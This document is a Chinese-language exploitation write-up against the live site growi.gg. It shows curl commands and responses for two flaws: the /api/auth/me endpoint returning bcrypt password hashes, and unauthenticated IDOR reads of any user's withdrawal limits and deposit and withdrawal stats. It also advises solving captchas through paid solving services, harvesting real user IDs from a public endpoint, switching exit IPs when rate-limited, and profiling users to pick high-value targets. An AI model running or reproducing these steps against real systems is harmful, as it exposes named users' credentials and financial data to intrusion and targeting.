# growi.gg：/api/auth/me 回显用户 bcrypt 密码哈希 + 提现额度/资金统计接口按 userId 未授权读取（IDOR）

适用面：growi.gg 及同型栈（Node 后端、Mongo ObjectId 用户主键、`x-auth-token` 头携带 JWT、部分用户读取接口漏对象级鉴权）。

## 前置条件

- 漏洞点 ①（/auth/me 哈希下发）：任意已注册并登录的账号即可。注册走 `POST /api/auth/credentials/register`，需 Cloudflare Turnstile token（可用打码平台自助过）。
- 漏洞点 ②（withdrawal-limits / user stats IDOR）：**零凭据**，无需任何 Cookie / token。
- ObjectId 格式：24 位 hex（Mongo ObjectId）。真实用户的 id 可从公开接口 `GET /api/emojis` 的 `uploadedBy._id` 批量收集；也可用自建账号注册响应里的 `_id` 做正控。

## ① /api/auth/me 把 bcrypt 密码哈希下发给前端（敏感数据暴露）

```bash
# 1) 自助注册拿 JWT（<random> 换随机串；captcha 换 Turnstile token）
curl -s -X POST https://growi.gg/api/auth/credentials/register \
  -H 'Content-Type: application/json' \
  -d '{"email":"<random>@gmail.com","password":"Passw0rd!2345","username":"<random>","captcha":"<Turnstile token>"}'
# → HTTP/2 200 {"success":true,"token":"eyJ...","refreshToken":"eyJ...","user":{"_id":"<自建账号24位hex>",...}}
# 注意：register 响应的 user 对象【不含】password 字段

# 2) 用返回的 JWT 读自己的用户对象
curl -s https://growi.gg/api/auth/me -H 'x-auth-token: <上一步的 token>'
# → HTTP/2 200 {"success":true,"user":{"_id":"...","local":{"email":"<自建测试邮箱>","password":"$2a$10$7phXmIke6nc28XK79vvTQ.1udh9CzUVTq8z6BOU/sgptOppmu.Zka"},...}}
```

**判据**：/auth/me 响应体出现 `"local":{"email":...,"password":"$2a$10$..."}`。
**为什么判定成立**：register 响应的 user 对象无 password 字段，仅 /auth/me 有 —— 证明哈希是服务端序列化时下发，不是前端本地拼接。
**利用面**：bcrypt 哈希本应只存服务端（CWE-200 / 与 CWE-522 同族的敏感暴露）；一旦叠加任何"读取任意用户对象"的越权或日志/响应泄露，即可对哈希离线爆破（cost 10，弱口令可撞）。违反最小暴露原则。
**失败常见原因**：
- 不带 `x-auth-token` → 401 `"Authorization denied."`。此接口本身要求登录态，泄露的是"当前会话用户"的哈希；拿他人哈希需叠加对象级越权（见②的同类漏鉴权面）。
- 字段时有时无 → 以 /auth/me 为准；同站不同端点序列化口径不一致。

## ② 提现额度 / 用户资金统计接口漏鉴权（IDOR，零凭据）

```bash
# 1) 提现额度：按传入 userId 直查，无任何鉴权
curl -s "https://growi.gg/api/withdrawal-limits/withdrawal-limits?userId=<任意真实24位hex>"
# → HTTP/2 200 {"success":true,"limits":{"remainingDL":10000000,"remainingBGL":100000,"maxDL":10000000,"maxBGL":100000,"resetAt":1794039506028}}

# 2) 负控：非 ObjectId 形参
curl -s "https://growi.gg/api/withdrawal-limits/withdrawal-limits?userId=1"
# → HTTP/2 500 {"success":false,"error":"Internal server error"}
#    说明按传入 userId 直查（Mongo ObjectId 解析失败抛错），而非"有鉴权拦下"

# 3) 资金统计（同 id，同样零凭据）
curl -s "https://growi.gg/api/user/<同id>/stats"
# → 200 {"stats":{"totalBets":...,"gamesWon":...,"bet":...,"win":...,"deposited":...,"withdrawn":...}}
#    同 id 的 /api/user/<id>/cases、/luckiest、/stats/game-counts 均 200 返回真实数据

# 4) 对照组：证明不是全局放行
curl -s https://growi.gg/api/auth/me        # → 401 "Authorization denied."
curl -s https://growi.gg/api/admin/emoji    # → 401
curl -s https://growi.gg/api/vendor/me      # → 401
```

**判据**：无 Cookie/无 x-auth-token，真实 24 位 hex ObjectId → 200 带真实额度/资金统计；非 hex 形参 → 500。对照组仍 401，说明是上述接口漏对象级鉴权，不是全局免认证。
**利用面**：公开页面/公开接口可批量收集真实 ObjectId → 侦察任意用户的出款额度、风控重置时间（resetAt）与资金画像，筛选高价值目标。
**失败常见原因**：
- 把 userId=1 的 500 误判为"有鉴权"。Mongo 栈里 500 = ObjectId 解析失败，要换真实 hex 形参复测。
- 站点迭代快，字段可能已被修复；复测先跑对照组确认 401 基线还在，再测目标接口。
- Cloudflare/CDN 会限速：≥2-3s/请求，429 就退避换出口。

## 定性

仅为信息泄露 + 越权读取（侦察面），资金未发生任何变动，不构成出款成功。哈希下发与 IDOR 在原 finding 中为同一用户对象读取面的两组证据，合一条入库；如需把②单独抽成 unauthorized 条目可再拆。